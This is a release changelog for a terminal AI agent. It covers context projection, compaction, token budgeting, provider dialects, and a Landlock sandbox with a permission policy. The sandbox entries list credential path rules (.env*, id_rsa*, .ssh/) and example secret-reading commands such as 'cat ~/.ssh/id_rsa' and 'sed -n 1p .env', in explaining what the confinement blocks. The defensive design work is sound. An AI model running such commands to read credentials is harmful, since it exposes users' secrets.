- `App::drafted` counts a message being typed, and the status line adds it to the anchored figure. A
  slash command counts as nothing.
- `/budget` says which of the two figures the corner shows and what the anchored one is built from.
- The context pane marks a row the counter would not price as `0+` rather than `0`. "Measured, and
  free" and "nothing priced this picture" were the same cell.
- A `Content::Blob` item draws as `[image/png, 12.05kB]`. This program renders no pictures.
  `/request`, `/payload` and `/raw` name it rather than printing megabytes of base64 - by shape
  rather than by length, so a long tool result is not cut.

### changed

- The chat is derived from the context rather than accumulated beside it. `App::transcript` is gone;
  `App::conversation` reads the context every frame and `App::loose` holds only what that cannot
  account for - mid-stream fragments and chrome.

  Gone with it: `Entry::item`, `Entry::was`, `App::attribute`, `App::attribute_waiting`,
  `App::resay`, `App::edit_of`, `App::said`, `App::retell`, `App::last_turn`. All answered one
  question - which line goes with which item - that a derived conversation never asks. `App::replay`
  now says only what a resumed session picked up.
- The chat shows the conversation the model is in: an item that is not projected is not on it. This
  reverses a decision - the context tab is already the record of what happened, so the chat answers
  "what is going" and the tab answers "what happened". An elided item stays, marked, because it *is*
  in the request; so does a turn whose tool call has not been answered yet.
- An elided turn reads as the projector's own marker, taken out of the projection rather than
  assembled again.
- An edit reads where the turn it replaced was. `App::in_order` places an item that replaces another
  in the other's place; `commit_edit` records which on `meta`, so a resumed session draws it there
  too. An edit supersedes, so otherwise a correction to the first question read last.
- A turn rewritten in place reads as it is now - there is no copy of the words taken on arrival.
- The rewrite line is `~ [id] · rewritten here, N earlier version(s)`, drawn for any rewrite.
- The chat drops the lines naming what a tool call cost, what the output limit took, and the stub
  above a rewritten turn - each is a fact about an item and a column on the context tab.
  `{tool} reported an error` survives.
- `App::ask` says, pushes and attributes a message as one act. `--message` did the first two, so the
  opening line of every `-m` session was unreachable by any context change.
- A reference's chat line names what the item carries and what nobody could price, derived off the
  item - which is why `/attach` says nothing for itself.
- `-f` takes any file through `attach::attached`, not only a text one.
- `Trim` takes a tool result carrying a blob first, and the size arithmetic gets no say about one.
  Every counter puts a blob at `0` tokens, and the pass runs on two rules that both read that
  figure. Size decides nothing in either direction: an eight-pixel PNG is a hundred bytes and 255
  tokens at a vendor charging 85 plus 170 a tile.
- `Trim::should_compact` answers yes to anything in the request the counter would not price. Without
  it a context that is mostly pictures never reached the threshold. `plan` still answers `None` when
  there is nothing it may take.
- The pass's summary names the blobs it took.
- `/budget` says how many pieces of content the counter would not price, and names the counter.
- `provider::connect` and `provider::gemini::connect` read `KAMCHATKA_API_KEY`,
  `KAMCHATKA_BASE_URL`, `KAMCHATKA_CONTEXT_LIMIT` and `KAMCHATKA_NO_ATTRIBUTION` and pass them in.
  The providers read no environment at all now. Nothing changes for anyone running the program.
- Two fewer direct dependencies: `reqwest` and `rustls` belong to the providers.

### fixed

- Past the limit the corner says `· the compactor runs first`. A pass runs when a request is
  *built*, so a tool loop left the corner at 270% in red while the request that followed cost 1,100.
  With no compactor it claims nothing.
- A file put in the context is announced once. The derived line is the one that cannot go stale.
- `/budget` no longer puts a Rust type path in the middle of a sentence.
- The compactor no longer fills the context it is clearing. Every pass wrote a summary and nothing
  took one back out, since a summary is a `Reference` and the pass only considers tool results - at
  a 6,000-token limit, twenty-one identical summaries and a quarter of the budget. Each pass now
  supersedes the last one's.
- A call waiting on a decision is not drawn as something the model is not being shown. The projector
  leaves a turn out while one of its calls has no result, so the chat drew "an assistant turn with
  no content and no answered calls" above the very call being authorised.
- `/model` and `/provider` drop the anchor. `App::anchored` documented that fallback and nothing
  implemented it.
- The corner figure cannot fall to `~0` and stay there. `Anchor` subtracted the whole of what each
  item *holds* from the provider's figure, so an elided item contributing one line had twelve
  thousand tokens taken off. It records which items' content was in the request and what the markers
  came to, separately.

### removed

- `kamchatka::provider::OpenAiCompatible`, `kamchatka::gemini::Gemini`, `provider::Endpoint`,
  `provider::same_model`, `provider::NOT_A_STREAM` and the `gemini` module. Both providers are now
  [`nachalnik-providers`](https://crates.io/crates/nachalnik-providers); nothing they do has
  changed. They moved because nobody else could use them - the runtime ships no provider by design,
  and the only two complete implementations were locked inside a terminal program.

## [0.6.1] - 2026-09-09

### added

- `/params` warns when a parameter would make the answer unreadable. Inception's `diffusing` sends
  the whole answer again at each denoising step, so a 120-character answer arrived as 1,443
  characters of drafts. A warning and not a refusal: parameters go to the provider verbatim.

### fixed

- What a turn cost to generate is on the screen, with the reasoning as a share of it:
  `1,412 out, 1,139 of it reasoning`, through one renderer in all four places. A model charged for
  reasoning it does not send back is said so once.
- The Gemini dialect's `output_tokens` includes the thinking. `candidatesTokenCount` alone
  understated a thinking-heavy turn fifty to one.
- A model listing is read under either name the dialects publish: `supported_parameters` and
  `supported_sampling_parameters`. The narrower name lists sampling knobs only, so
  `Endpoint::lists_every_parameter` says which kind of list is behind an answer and `/params` words
  an incomplete one as a note rather than an error.
- Thinking sent as a finished summary is read: `{"content": ..., "status": "complete"}` on the chunk
  rather than in the delta. More than one arrives per turn, each covering the reasoning since the
  last, so they are appended. A streamed request needs `reasoning_summary_wait: true` beside
  `reasoning_summary: true`, or the stream ends before any summary exists.
- A refused request is reported by the sentence inside it, including when `error.message` is a list
  rather than a string. Where the wording names nothing, `loc` is prepended.
- One failure is one red line. The guard was on the event and not on the outcome wrapping it.

## [0.6.0] - 2026-09-08

### added

- `/limit`, which is how much of each tool's output the model is shown, and now changeable.
  `/limit read 64000` moves one from that tool's next call onward; `Tool::spec` is called afresh for
  every request, so it lands without a restart. The limits live in one shared `Limits` table. Rows
  are numbered and the number is one the command takes. The already-shortened call is recovered a
  different way: its whole is archived beside the copy the model saw.
- The conversation marks which of itself the model is still being shown. An excluded, archived,
  elided or superseded turn keeps its place and words, with a rule down its left and a line naming
  the item and why it is out. Marked rather than hidden. The reading asks the projection, not the
  item's state. `app::Entry` grew public `item` and `was`.

### changed

- A session is named for when it started, in UTC, and that name is its two files:
  `/tmp/kamchatka/2026-09-08T06-45-17Z.jsonl`. `App::session_stamp` does the calendar in Howard
  Hinnant's `civil_from_days` - no dependency for a filename. Still to the second, so two sessions
  inside one second collide as before.
- A permission question stands in the prompt's place on the chat tab rather than as a modal overlay,
  and the prompt is on the chat tab only. Being asked whether `amend` may elide item 22 used to mean
  deciding with the box covering the list saying what item 22 is.

  The settling window is gone with it: a question used to take every key on arrival with a 300ms
  timer deciding which, and one session granted `shell` for the rest of it with the `a` of "what".
  `tab` is what gives a question the keys now. It takes the prompt's rows rather than sitting above
  them, so a short window cannot leave the prompt holding the keys off-screen. What was typed is not
  lost - the prompt is not drawn rather than cleared.

  `App::locked_key` is the guard: until `tab`, only the keys that scroll the conversation do
  anything. The panel carries `[tab] puts the keys here, and then:` rather than promising a key it
  has not got.

  This removes public API: `app::SETTLING`, `App::open` and `Overlay::Permission` are gone, replaced
  by `App::asked`, `App::prompted` and `App::question_scroll`.
- The permissions tab names the policy and what it answers about everything not listed:
  `Careful · anything it has not been told about: ask`. Both halves come from the policy -
  `Careful::untold` is what `Careful::stance` falls back to. With nothing decided, the tab says the
  emptiness is not permission.
- An item's `as stored` page opens with `included_because` where there is one.
- `/budget` says how much of the last request the provider served from cache. It prices a *change*
  rather than a request: the front of a request is the tool definitions and oldest messages, so
  anything rewriting them is paid for in full next time.
- `amend`'s `note` says what it is for. Thinking belongs to the turn that produced it, has no
  identifier, is not reliably carried back, and is not a row on the context tab. A note is an item:
  numbered, projected into every request, pinnable, visible.
- A fork leads with the answer and puts the thinking after it, since an output limit cuts from the
  end. On one 34,287-byte fork the thinking was 68% and sat last.
- An edit reads where the turn was, with the row above saying what happened. Saying the new text
  instead is wrong: `say` appends, so an old edit lands after everything that followed it.

### fixed

- Nothing this crate's test suites write goes in `/tmp`. Each cleared its directory on the way in
  rather than out and the name carried the process id, so thirty runs left 810 directories.
  `tests/common::scratch` hands out one under `CARGO_TARGET_TMPDIR`. One path stays in the temp
  directory, because the claim it checks is that the temp directory is *not* opened up.
- Two sandbox tests stopped leaving a confined command's scratch directory behind: they called
  `output()`, which consumes the child, then removed a directory named for the *test's* own id.
- A repair the request needs every time is said once rather than after every message, in the present
  tense, and the count is the whole of it. The trace keeps every one.
- The chat tab's border lights like the other three. It went yellow when the keys were on the tab's
  body, which on the chat tab they never are. The prompt now answers "where does what I type go?" in
  the same yellow the pinned question uses.
- An undone edit comes off the conversation with the item it named. It is a reading now rather than
  a copy: `Entry::text` keeps what was said and `App::said` asks the item what it says now.
- `cargo doc` builds again - four intra-doc links named private methods from public documentation.
- `Trim` does not ask for a pinned result. `ContextState::sends_content` says yes to one, so the
  filter took it and the kernel refused - and the plan still carried a summary, so three turns
  produced three summaries saying a result had been elided when none had, three undos spent, and the
  request climbing 2,637 → 2,716 → 2,788.
- `/budget` drops the percentage from its account of what the counter learned. It was computed from
  `scale - 1`, the error as a fraction of the guess, while the sentence reads as a fraction of the
  truth - 54.3% against 35.2%.
- `amend`'s list of moves no longer implies an excluded item is still charged for. Measured,
  `archive` and `exclude` produce the same request to the token.
- `Trim` credits itself with the net of each elision and skips a result no bigger than its marker.
  Each elision buys back the content less one copy of the pass's reason, about 21 tokens - so twenty
  seven-token confirmations "recovered" 140 tokens and took the request from 852 to 1,190, through
  the limit the pass exists to hold.
- A stream that stops arriving keeps what arrived, rather than failing the turn and dropping tokens
  already billed for. Retrying is worse: every attempt is billed. Both dialects, via the shared
  conformance suite.
- A row the projector repaired away says what it is holding. Whether an item is going cannot be read
  off its *state* - an item repaired away is `Active`, holding everything, and not in the request.
  `App::costs` became `App::going`, and `Going::sends_content` is what every column, reason, filter
  and figure asks. One projection per frame.
- One word per mechanism, in `amend` and at the prompt. The `prune` action with a `state` argument
  put one move's word over five, so "prune to pin it" was the documented way to protect something.
  The five moves are actions now, each named for the state it leaves behind; `/prune` becomes
  `/exclude` and `/keep` becomes `/pin`. The old spellings are still accepted, and the help names
  each as an alias of the new one.
- The question about an `amend` names each item the way the context tab does, and expands a `select`
  into what it matches. Only for the two tools this program installs itself.
- A leading `~` is refused in words rather than becoming a directory called `~`. Not expanding is
  the right default and is kept; the three file tools share one `PATH_ARG` describing the rule, at
  87 tokens across the definitions.
- The `~` refusal says the same path will be refused again as it stands, and names no other concrete
  path - every concrete path in a refusal is read as a path to try. The literal-`~` spelling moved
  into `PATH_ARG`.
- `amend` accounts for a change with the reason for *that* change, so a note is not told its extra
  tokens are the marker of an elision it did not perform.
- A move given a `label` instead of `ids` is told the spelling: `select: "label:secrets.txt"`.
- The status line's give-way ladder gained the rung it was missing: after the address, the vendor
  prefix goes, then the name is cut from the left.
- A provider's notice reaches whoever holds the `App`, via `on_outcome`, so it sits with its turn.
- A compaction pass counts elisions, not only removals. The compactor here only ever elides, so
  every pass announced itself as `compacted: 0 items out`.
- Blank lines a provider puts in front of a message are not drawn. The item keeps what arrived.
  Cosmetic in the conversation and not in a tool result, whose preview is the first six *lines*.

## [0.5.0] - 2026-09-06

### added

- <kbd>ctrl+home</kbd> and <kbd>ctrl+end</kbd> go to the beginning and end of the conversation.
  Control is held because <kbd>home</kbd> and <kbd>end</kbd> belong to the prompt.
- `--sandbox-read PATH` opens a path for reading only, beside `--sandbox-allow`, which opens one for
  reading and writing. A confined `cargo build` fails on `~/.rustup/settings.toml` in a way that
  looks like a missing compiler; `--sandbox-allow ~/.rustup` would have fixed it and handed the
  model the ability to replace the toolchain.
- A refused confined command names the path outside its reach and what it can reach instead, under
  the status line where an output limit cannot take it. Landlock refuses with `EACCES`, which is
  also what the kernel says about somebody else's file. A refusal naming only reachable paths gets
  nothing.

### changed

- `sandbox::confine` takes `Option<&Path>` for the scratch directory and `sandbox::make_scratch`
  makes one, so "there is no scratch" is sayable rather than inferred.
- `network: deny` is described as refusing TCP, which is what Landlock's two network rights cover. A
  confined command can still send a UDP datagram. Nothing about the confinement changed.
- `--requests 0` says in `--help` that it means no limit.

### fixed

- The budget no longer charges for thinking this dialect cannot send. `send_reasoning` is on by
  default but `to_wire` has never put it on the wire and cannot. One turn with 3.4KB of thinking was
  charged 928 tokens against a request carrying 73. `Calibrating` cannot correct it, since the wedge
  grows with the number of reasoning turns while the scale is a single cumulative multiplier. The
  projection is `Endpoint::projection` now, rather than a second decision made in `main.rs`.
- `/load` puts every token figure on one scale, going through `Kernel::recalibrate` before counting.
  It counted first and corrected afterwards, so a context that came to 3,998 tokens read 2,002.
- `/budget`'s two halves answer the same question. The figure came from `tokens_withheld`, which
  counts an elided item, and the count beside it from what is not projected, which does not - so it
  read `held back: 9,004 tokens in 0 items`.
- `Trim` looks at what an item is *sending*. Its candidates were the projected tool results, and an
  elided item is projected as a marker - so every already-elided item came back as a candidate, the
  plan was never empty, and a summary went in before every request.
- `/load` hands over the tool call identifiers the snapshot already used; it dropped `used_calls` on
  the floor. The runtime grew `Kernel::reserve_calls` for it.
- The `shell` tool's temporary directory is created exclusively at `0700`. It has to be predictable,
  and `create_dir_all` was satisfied by anything already there, including a symlink left by another
  account.
- `introspect` declares the `whole` argument it reads. Three places told the model to use it while
  the schema did not declare it.
- The policy's two per-call notes drop the oldest past thirty-two rather than all of them.
- `amend`'s `note` does not spend two of the person's undos to write one thing down.
- A long answer keeps its beginning. The transcript bounded a still-arriving entry at eight thousand
  bytes and replaced what came before with `[...]`, and nothing put it back. The bound is on a
  tool's output and nothing else.
- Git survives a configuration it cannot read. Under Landlock `access(2)` answers from the file's
  own permissions, so git was told `~/.gitconfig` was readable, got `EACCES` opening it, and took
  the *unreadable configuration* branch - exit 128 for every git command in a confined session. Such
  a command is now handed `GIT_CONFIG_GLOBAL` pointing at nothing.
- A multi-byte character split across two reads is no longer destroyed. Both providers decoded each
  chunk lossily as it arrived, so `zażółć` came back `za??ółć` and went into the context, the
  transcript and the log. The buffer holds bytes and only whole lines are decoded.
- A confined command cannot truncate a file outside the working directory. The ruleset was built on
  ABI 1, and a right a ruleset does not *handle* is not restricted at all; truncation has had its
  own right since ABI 3, because `truncate(2)` takes a path and never opens the file. The ruleset
  asks for ABI 3, which brings `Refer`.
- A credential rule matches the resolved path rather than the raw argument split on `/`, so a `path`
  of `.env/` no longer opens `.env` unmatched.
- The pattern matcher backtracks - it took the first `find` hit, so `a*bc` refused `abcbc`.
- The session written on the way out goes into a `0700` directory.

## [0.4.0] - 2026-09-05

### added

- Every session is written out when it ends, to a temporary directory, with the path printed last.
  `--no-record` turns it off. The old condition was backwards: a session that ended badly is the one
  worth reading and the one that left nothing.
- `/params` shows what else the model takes and names any set parameter it does not. An unaccepted
  parameter is sent, ignored, and nothing says so, so a `seed` set for a reproducible run buys
  nothing and looks like it worked. Read from the listing the context limit already comes from.
- A `prune` that hides items while the agent has written nothing down says so, and names `note`. A
  run elided seventeen tool results in one call and then answered ten questions from a context
  holding none of it - wrong on every one, inventing a crate and seven enum variants.
- `look` returns a long item as its start and its end; `whole: true` asks for all of it. Reading an
  item copies it into the context, so a model inspecting a 9,000-token result to decide whether to
  keep it pays nearly what keeping it costs.
- Hiding an item says how to get it back, and names `undo`.
- `state` accepts any spelling for putting something back - `unelide`, `unexclude`, `unarchive`,
  `unpin`, `include`, `active` - deliberately left out of the schema's `enum`.
- The error for an unrecognised `state` says what each one does, not only what it is called.
- A prune that made the request *bigger* says so. An elided item's marker carries the reason for
  eliding it, which on a short item costs more than the content did.
- The requests say which program made them, where the endpoint ranks programs. This crate's
  directory and the word `kamchatka`, sent only to OpenRouter, matched on the authority so
  `openrouter.ai.example.com` is not it. `KAMCHATKA_NO_ATTRIBUTION` turns it off.
- <kbd>f</kbd> on the context tab lists only what the next request carries: it hides every row with
  a figure in the `held` column. Nothing is changed and nothing is logged. Asking for a hidden item
  by number says it is hidden rather than absent.
- `--forget-truncated` drops a tool's whole output once shortened rather than archiving it. The cost
  is in the file: one `grep` into `./target` put 11MB of build noise into every save. Keeping it is
  still the default.

### fixed

- A request that stalls is waited out, like a busy server. A connection that timed out used to take
  the session with it - eleven of fourteen runs against one upstream died that way while the same
  model answered a single request in six seconds. A refused connection is deliberately not retried.
- A request not yet answered is watched like a stream: `esc` stops it, silence is reported at ten
  seconds and then at intervals, and it gives up after 150. Only the stream was watched, so all of
  that began at the first byte; the longest measured case held the terminal for eighteen minutes.
  Google's dialect gets it too.
- Both readmes said the sandbox reaches further than it does. The system paths are readable on
  purpose, because a command that cannot read `/usr/bin` cannot be a command. Both now give the two
  commands that show the line: `cat /etc/passwd` works, `cat ~/.ssh/id_rsa` does not. The file tools
  refuse `/etc/passwd` by their own code and always did.
- A tool call numbered from one no longer leaves a phantom call at zero. The streamed `index` says
  which call a fragment belongs to and is not a position in a list; it is looked up now, so any base
  works and so does a provider that skips a number.
- An error arriving *mid-stream* is read too - it sends the object on its own with `message` at the
  top, where a refused request nests it under `error`.
- A refused request reports the server's sentence rather than its whole envelope. A spent daily
  quota came back as six hundred characters of JSON including the account's `user_id`, into the
  session log, which is a file people send each other.
- `Retry-After` is honoured where the server sends one, and past a minute this stops rather than
  sitting through four doublings. A per-minute limit answers `5`; a spent daily quota answers with
  the seconds until midnight.
- `amend` points a state-named action at the argument it belongs to, so a word it knows anywhere
  comes back with the call that would have worked.
- A figure too wide for its column no longer takes the columns from its neighbour. The `held` column
  is the one where an unbounded number can turn up; it is abbreviated when it will not fit.

## [0.3.0] - 2026-09-01

### added

- `Careful` hands its reason for a refusal to the model as well as the screen, through
  `PermissionPolicy::why`. The model used to read `the call was not permitted`, from which a
  standing `deny` and a one-off `n` are indistinguishable.
- A working marker: three dots under `asking` or `running`, joined after five seconds by elapsed
  time. Which dot is lit comes from the clock, so it stops where it is if the screen stops drawing.
- `/load [PATH]`, the other half of `/save`, as a context operation rather than a restart. Nothing
  is destroyed: the current context is archived, pinned items stay, the saved items arrive as new
  items with their parameters and calibration, and `u` twice puts it back. Refused while a turn is
  running or a call is waiting.
- <kbd>enter</kbd> on a context item opens a paged box moved between with `←` and `→`. `to the
  model` is what the item puts into the next request, read out of the projection of the whole
  context; `as stored` is what the item holds. It opens on the first.
- `v1`, `v2`, … pages: what an item said before it was rewritten, newest first, up to eight deep.
  `amend revise` replaces in place, so the old text exists nowhere but `context.replaced`. No
  runtime change.

### changed

- **Breaking, for the library:** `Overlay::Permission` is a struct variant carrying its own
  `scroll`, and `Overlay::Text` holds `pages` and `page` where it held one `body`.
- The trace says what its events carry. A third printed a dotted name against an empty line,
  including `context.replaced`. A test refuses a name with nothing beside it.
- The trace gains a gap column, blank under a tenth of a second. A log with no clock cannot answer
  which step was slow, and timestamps would make somebody subtract.
- The context pane has two token columns: `sending`, read out of the projection, and `held`. One
  column reported what an item held under a heading saying what it cost.
- The label column is as wide as the widest label rather than a fixed twenty-six.
- One word per mechanism: an output limit **truncates** and a compactor **elides**. Both were called
  "shortened", in the same pane on adjacent rows.
- The tool definitions are written for the thing that reads them - every argument says what it is
  for. `shell` says it is confined **when it is**, because a command stopped by Landlock returns an
  ordinary permission error and a model that cannot tell those apart tries `sudo`.
- Nothing a model reads is written in this program's own vocabulary - no `at the terminal`, which
  reads to a model like a state it should recognise.
- A path outside the sandbox tells the model what it can do instead, rather than suggesting a
  restart with `--sandbox-allow`.

### fixed

- A stopped `shell` command keeps the line saying so: it is on the exit line, first in the result,
  where an output limit cutting from the end cannot take it.
- A markdown table wider than the window is drawn rather than wrapped as prose: columns give widest
  first down to a floor, cells wrap with their styling, and the delimiter row's colons decide
  alignment.
- The greeting is `ui::GREETING`, with a test that the keys it names do what it says. Both halves of
  the old one were wrong.
- `ctrl+p` in an empty session says there is nothing in the context yet and what puts something
  there, rather than the runtime's sentence for a rule it is enforcing correctly. When the context
  is not empty and still sends nothing, the list of what was left out goes above the answer - it
  used to be thrown away, because the error returned before the list was built.
- A stalled request says so: silence for ten seconds is reported, again every thirty, and given up
  on at a hundred and fifty. The heartbeat only made a silent stream interruptible.
- The retry budget for a busy server belongs to the request rather than the session.
- The conversation stays where it is scrolled to. Every streamed fragment used to set the window
  back to following the newest line. `ctrl+e` follows again.
- A permission question whose arguments are longer than the screen keeps its answers. It is three
  regions now, with the arguments scrolling between the header and the answers. Both overlays
  remember how far they really scrolled rather than how many times a key was pressed.

## [0.2.0] - 2026-08-30

A second wire format, in which a turn keeps its order, and two tools an agent reads and manages its
own context with.

### added

- `--gemini` talks to Google's own API. `generateContent` answers with `content.parts[]` in the
  order they were produced, where the compatible shim flattens that into a `content` string beside a
  `tool_calls` array. Recorded as `Content::Blocks` and sent back the same way, with
  `LinearProjector::send_blocks` on.

  Signatures are the reason to bother: this API answers `400 Function call is missing a
  thought_signature` to a turn returned without one, and it signs text parts as well as calls.
  `finishReason` does not decide the stop reason - it says `STOP` for a turn that asked for three
  tools.
- `provider::Endpoint`, the half of a provider the person at the terminal drives: where the requests
  go, what is served, which model, what the last retry was about. `App` holds an `Arc<dyn Endpoint>`
  and never learns which wire format is behind it.
- `introspect` and `amend` read an ordered turn. The guard stopping `amend` excising the turn it is
  speaking in finds that turn by its calls wherever they are recorded.
- `--introspect`, and `/introspect` while running, offer two tools for reading and managing the
  model's own context. Off by default.

  `introspect` reads. `look` lists every item with its state, cost and the projector's reason for
  leaving it out, and reads any in full. `budget` is what a decision about what to give up is made
  from: the next request against the limit, split into context and tool definitions, what the last
  one really cost, the correction learned from the difference, and the most expensive items
  *actually* going in. `request` summarizes rather than quotes - the request *is* the context, so
  quoting would double every token being asked about. `draft` and `fork` snapshot the context,
  resume it as a second kernel with no tools and one request, and return only what it said. A fork
  can think and cannot act.

  `amend` manages. `prune` moves items between states, by `ids` or `select`. `revise` rewrites an
  item, recording the old text as `context.replaced`. `note` writes into the context, attributed to
  `agent`, pinnable. `undo` and `redo` walk this tool's own changes - deliberately not
  `Kernel::undo`, whose stack belongs to the person and whose top while a tool runs is the assistant
  turn that asked for the call. A reason is required on every change. A pinned item, a system
  instruction and the turn the model is speaking in are refused.

  Two tools rather than one with a mode argument: a `ToolSpec` declares its capabilities once, so
  one tool would make "may it read its own context?" and "may it rewrite a tool result?" the same
  question. They hold a weak handle to the `App`'s kernel, so `/introspect` taking them away really
  takes their reach away.

## [0.1.0] - 2026-08-29

The first release: a terminal agent built on `nachalnik`, and a demonstration of it.

### added

- Four tabs, each taking the whole window: `chat`, `context`, `trace`, `permissions`. `ctrl+t` for
  the next, `alt+1`–`alt+4` for one in particular, `tab` between the prompt and the open tab. A
  message sent into a running turn waits, says so, then gets a turn of its own. The prompt wraps at
  word bounds and grows to hold every row; a pasted block arrives as the lines it was pasted as, via
  bracketed paste. A scrollbar runs down the right border rather than in a column of its own.
- The context tab is a table: every item, its kind, cost, whether it is going into the next request,
  and what the model will read of it - or why not, in the projector's words. `space` cycles how much
  the model gets, `p` pins, `enter` reads the whole, `u` undoes, `23G` goes to item 23. The middle
  step is the one worth a key: taking a tool result out makes the projector drop the call that asked
  for it, and eliding leaves the call answered.
- `e` on a context item changes what it says, through `Kernel::supersede`.
- The trace tab is every event as it happens, in the session log's own names, two aligned columns,
  wrapped rather than cut off.
- A `permissions` tab: every capability the policy has an opinion about *and* every capability a
  registered tool declares, what the policy will answer, and which tools that covers. `space` cycles
  a row; `a`/`n`/`r` set one directly. The permission prompt writes to the same table. Cycling back
  to `ask` takes a row off the tab.
- **Every stance starts at `ask`**, `read` and `network` included. Both `read: allow` and
  `network: deny` would be answers given on somebody's behalf before they had been asked.
- Permissions are finer than a capability: `Careful` holds path rules as well as stances - `.env*`,
  `*.pem`, `id_rsa*`, `.ssh/` and a few more, all `ask` - and the strictest of everything consulted
  wins. They bind `read`, `write` and `edit` and deliberately not `shell`, since a check over a
  command string would refuse `cat .env` while waving `sed -n 1p .env` through.
- The permission question names everything the policy consults, and `[a] always` answers for all of
  it including calls already waiting. Arguments are shown as the lines they are; `[i]` shows the
  JSON verbatim. A question arriving while somebody is typing does not take the typing as an answer.
  `d` drops every waiting call with one reason, and the model is told.
- A call the policy refuses on its own says which stance refused it.
- Four tools (`read`, `write`, `edit`, `shell`) and a policy that asks about all of it. "Always"
  answers for a capability rather than a tool name. The `network` stance is consulted for a `shell`
  command naming a program that goes out to the network, because no tool declares
  `Capability::Network` and a model that wants the network writes `curl`. The heuristic is over the
  command as written rather than a sandbox, and says so.
- **The `shell` tool runs under [Landlock](https://landlock.io)**, so the stances are enforced
  rather than reported: `network: deny` is refused by the kernel at `connect()` and `write: deny`
  makes the working directory read-only. Applied by re-executing this program in a mode that
  confines itself and then *becomes* the command - Landlock restricts the calling thread, and the
  `exec` means the domain is inherited and a stopped call kills the command rather than a helper. A
  directory of the run's own is handed over as `TMPDIR`; `/tmp` itself is not opened up.
- `read`, `write` and `edit` are held to the same boundary by their own code, resolving `..` and
  symlinks before comparing. Weaker in kind than a ruleset, and said to be.
- `--sandbox-allow PATH` opens another path, `--no-sandbox` turns the whole thing off, and the
  permissions tab says which of `shell: confined` and `shell: a command can do any of these` is
  true. If it cannot confine, the shell runs unconfined and the tab says so.
- The model's answers render as markdown, via `tui-markdown` with this crate's own styling - the
  defaults put a coloured slab behind headings and code. Nothing else is treated as markdown: a
  tool's output is what the tool said.
- Fenced code blocks are syntax-coloured by token *name* via `synoptic`, split out before the
  markdown renderer sees them, so a block still streaming in is a block.
- The secondary things are `Gray` rather than `DarkGray`, which is the terminal's bright *black* and
  sits a shade off the background on many themes.
- `/step` performs exactly one transition instead of a whole turn, which is the only way to stand in
  `State::Ready`.
- `/seams` says what is plugged into each of the runtime's six parts, asked of the kernel.
- `/tools drop ID` stops offering a tool from the next request onward.
- `ctrl+p` heads the request with what the projector left out and what it repaired.
- `/budget`, and a `~` on the status line's estimate beside what the provider really charged.
- Cooperative stopping on `esc`: the provider returns what it streamed, the shell tool kills the
  command and everything it started, since it runs in a process group of its own, and still answers
  the call. Both wait on a heartbeat rather than the next byte.
- A compactor that elides the oldest tool results past `--compact` of the limit, refused anything
  pinned. It elides rather than removes, so each call keeps its answer. Nothing is deleted.
- MCP servers with `--mcp '[name=]cmd args'`, behind the default `mcp` feature. The name prefixes
  the server's tools and is what an "always" grant is for.
- `/model [ID]` and `/provider [URL [ID]]` show or change the model and address without restarting.
  Both are shown, because the same model name at a different address is a different model. The key
  is not changed with the address: a key typed at the prompt would be a key in the transcript.
- `/models [FILTER]` asks the endpoint what it serves and marks the one in use with `▸`. The ids
  belong to the address, so `/model` was a command you could only use if you already knew what to
  type.
- The status line carries the host beside the model name; where it does not fit, the address gives
  way rather than the figures.
- **The TLS is `rustls` over `ring`**, so building needs nothing installed first. In reqwest 0.13
  `default-tls` means rustls with `aws-lc-rs`: 1,659 C files and, on some platforms, cmake and NASM.
  `ring` is 17 C and assembly files and no system libraries.
- `--help` lists the environment as well as the flags. `KAMCHATKA_BASE_URL` and
  `KAMCHATKA_CONTEXT_LIMIT` are read directly and so appeared nowhere the program would tell you
  about.
- `/save PATH` writes the event log and a resumable snapshot beside it; `-r PATH` picks it back up
  in a fresh process. Both take a path you chose - there is no session id and no server.
- Tested by drawing the screen into a `TestBackend` and reading the characters back, against a
  scripted model.
